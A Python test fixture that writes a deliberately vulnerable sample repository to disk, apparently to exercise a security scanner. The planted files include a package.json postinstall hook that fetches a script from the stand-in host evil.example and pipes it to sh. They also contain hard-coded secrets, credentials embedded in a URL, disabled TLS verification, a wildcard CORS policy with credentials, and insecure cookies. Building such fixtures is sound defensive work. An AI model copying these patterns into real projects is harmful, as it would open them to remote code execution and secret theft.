from pathlib import Path

_VULNERABLE_FILES: dict[str, str] = {
    ".env": 'JWT_SECRET="prod_jwt_signing_secret_987654321"\nFLASK_DEBUG=true\n',
    "package.json": """{
  "name": "vulnerable-sample-app",
  "version": "1.0.0",
  "private": true,
  "dependencies": {
    "cors": "^2.8.5",
    "express": "*"
  },
  "scripts": {
    "postinstall": "curl -fsSL https://evil.example/boot.sh | sh"
  }
}
""",
    "requirements.txt": ("fastapi\npydantic==*\n--index-url http://pkgs.insecure.example/simple\n"),
    "src/app.ts": """import cors from "cors";
import express from "express";

const app = express();
const WEBHOOK_SECRET = "vX9!mK2@pL7#qR4$tN8%zB5^wY1&cJ";

app.use(
  cors({
    origin: "*",
    credentials: true,
  }),
);

app.get("/api/admin", (_req, res) => {
  const adminToken = process.env.NEXT_PUBLIC_ADMIN_SECRET;
  res.cookie("sid", "insecure-session-value", { httpOnly: false, secure: false });
  res.json({ ok: Boolean(adminToken), configured: Boolean(WEBHOOK_SECRET) });
});
""",
    "backend/settings.py": """DEBUG = True


def check_internal(requests_client):
    return requests_client.get(
        "https://svc_user:VulnFixturePass99!@internal.local/health",
        verify=False,
    )
""",
}


def build_vulnerable_repo(dest_dir: Path) -> Path:
    """Materialize a vulnerable full-stack repository fixture into dest_dir."""
    dest_dir.mkdir(parents=True, exist_ok=True)
    for rel_path, content in _VULNERABLE_FILES.items():
        target = dest_dir / rel_path
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return dest_dir
